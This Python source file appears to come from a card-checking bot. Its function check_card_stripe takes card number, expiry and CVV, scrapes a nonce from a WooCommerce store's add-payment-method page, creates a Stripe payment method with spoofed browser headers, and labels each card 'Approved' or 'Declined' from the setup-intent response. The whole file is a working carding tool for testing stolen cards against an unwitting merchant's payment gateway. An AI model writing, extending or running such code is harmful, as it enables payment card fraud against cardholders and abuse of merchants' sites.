import asyncio
import json
import aiohttp
from Utils import parseX
import GlobalVariables
from SupabaseClient import load_bot_settings_from_supabase
from HttpClient import make_request
import time

async def check_card_stripe(session, cards):
    """
    Checks a card using the Stripe Auth gateway.
    """
    import GlobalVariables

    start_time = time.time()

    if not GlobalVariables.DOMAIN or not GlobalVariables.PK:
        await load_bot_settings_from_supabase()
        if not GlobalVariables.DOMAIN or not GlobalVariables.PK:
            return "Declined", cards, "<b>Bot settings (DOMAIN/PK) not configured.</b>", None, 0.0

    try:
        cc, mon, year, cvv = cards.split("|")
        year = year[-2:]

        headers = {
            "accept": "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7",
            "accept-language": "en-US,en;q=0.9",
            "cache-control": "max-age=0",
            "priority": "u=0, i",
            "referer": f"{GlobalVariables.DOMAIN}/my-account/payment-methods/",
            "sec-ch-ua": '"Google Chrome";v="135", "Not-A.Brand";v="8", "Chromium";v="135"',
            "sec-ch-ua-mobile": "?0",
            "sec-ch-ua-platform": '"Windows"',
            "sec-fetch-dest": "document",
            "sec-fetch-mode": "navigate",
            "sec-fetch-site": "same-origin",
            "sec-fetch-user": "?1",
            "upgrade-insecure-requests": "1",
            "user-agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/135.0.0.0 Safari/537.36",
        }

        req = await make_request(
            session,
            url=f"{GlobalVariables.DOMAIN}/my-account/add-payment-method/",
            method="GET",
            headers=headers,
        )
        await asyncio.sleep(0.5)
        nonce = parseX(req, '"createAndConfirmSetupIntentNonce":"', '"')

        headers2 = {
            'accept': 'application/json',
            'accept-language': 'en-GB,en-US;q=0.9,en;q=0.8',
            'cache-control': 'no-cache',
            'content-type': 'application/x-www-form-urlencoded',
            'origin': 'https://js.stripe.com',
            'pragma': 'no-cache',
            'priority': 'u=1, i',
            'referer': 'https://js.stripe.com/',
            'sec-ch-ua': '"Not)A;Brand";v="8", "Chromium";v="138", "Google Chrome";v="138"',
            "sec-ch-ua-mobile": "?0",
            "sec-ch-ua-platform": '"Windows"',
            "sec-fetch-dest": "empty",
            "sec-fetch-mode": "cors",
            "sec-fetch-site": "same-site",
            "user-agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/138.0.0.0 Safari/537.36",
        }

        data2 = {
            "type": "card",
            "card[number]": cc,
            "card[cvc]": cvv,
            "card[exp_year]": year,
            "card[exp_month]": mon,
            "allow_redisplay": "unspecified",
            "billing_details[address][country]": "BD",
            "pasted_fields": "number",
            "referrer": GlobalVariables.DOMAIN,
            "key": GlobalVariables.PK,
            "_stripe_version": "2024-06-20",
        }

        req2 = await make_request(
            session,
            f"https://api.stripe.com/v1/payment_methods",
            headers=headers2,
            data=data2,
        )
        await asyncio.sleep(0.5)
        pmid = parseX(req2, '"id": "', '"')

        headers3 = {
            "accept": "*/*",
            "accept-language": "en-US,en;q=0.9",
            "content-type": "application/x-www-form-urlencoded; charset=UTF-8",
            "origin": GlobalVariables.DOMAIN,
            "priority": "u=1, i",
            "referer": f"{GlobalVariables.DOMAIN}/my-account/add-payment-method/",
            "sec-ch-ua": '"Google Chrome";v="135", "Not-A.Brand";v="8", "Chromium";v="135"',
            "sec-ch-ua-mobile": "?0",
            "sec-ch-ua-platform": '"Windows"',
            "sec-fetch-dest": "empty",
            "sec-fetch-mode": "cors",
            "sec-fetch-site": "same-origin",
            "user-agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/135.0.0.0 Safari/537.36",
            "x-requested-with": "XMLHttpRequest",
        }
        data3 = {
            "action": "create_and_confirm_setup_intent",
            "wc-stripe-payment-method": pmid,
            "wc-stripe-payment-type": "card",
            "_ajax_nonce": nonce,
        }
        req4_text = await make_request(
            session,
            url=f"{GlobalVariables.DOMAIN}/?wc-ajax=wc_stripe_create_and_confirm_setup_intent",
            headers=headers3,
            data=data3,
        )

        end_time = time.time()
        delay = round(end_time - start_time, 2)

        try:
            response_json = json.loads(req4_text)
            if response_json.get('success') is True and \
               isinstance(response_json.get('data'), dict) and \
               response_json['data'].get('status') == "succeeded":
                return "Approved", cards, "<b>Succeeded</b>", response_json, delay
            elif response_json.get('success') is False and \
                 isinstance(response_json.get('data'), dict) and \
                 isinstance(response_json['data'].get('error'), dict) and \
                 response_json['data']['error'].get('message') == "Your card does not support this type of purchase.":
                return "Approved", cards, "<b>Card does not support this type of purchase.</b>", response_json, delay
            elif response_json.get('success') is False and \
                 isinstance(response_json.get('data'), dict) and \
                 isinstance(response_json['data'].get('error'), dict) and \
                 response_json['data']['error'].get('message'):
                return "Declined", cards, f"<b>{response_json['data']['error']['message']}</b>", response_json, delay
            else:
                return "Declined", cards, f"<b>Server Error: Unknown response from {GlobalVariables.DOMAIN}</b>", response_json, delay 
        except json.JSONDecodeError:
            return "Declined", cards, f"<b>Gateway Died (Invalid JSON Response)</b>", None, delay 
    except aiohttp.ClientError as e:
        delay = round(time.time() - start_time, 2)
        return "Declined", cards, "<b>Gateway Died (Network/HTTP Error)</b>", None, delay 
    except json.JSONDecodeError:
        delay = round(time.time() - start_time, 2)
        return "Declined", cards, "<b>Gateway Died (Invalid JSON Response)</b>", None, delay 
    except Exception as e:
        delay = round(time.time() - start_time, 2)
        return "Declined", cards, "<b>Gateway Died Unexpectedly</b>", None, delay 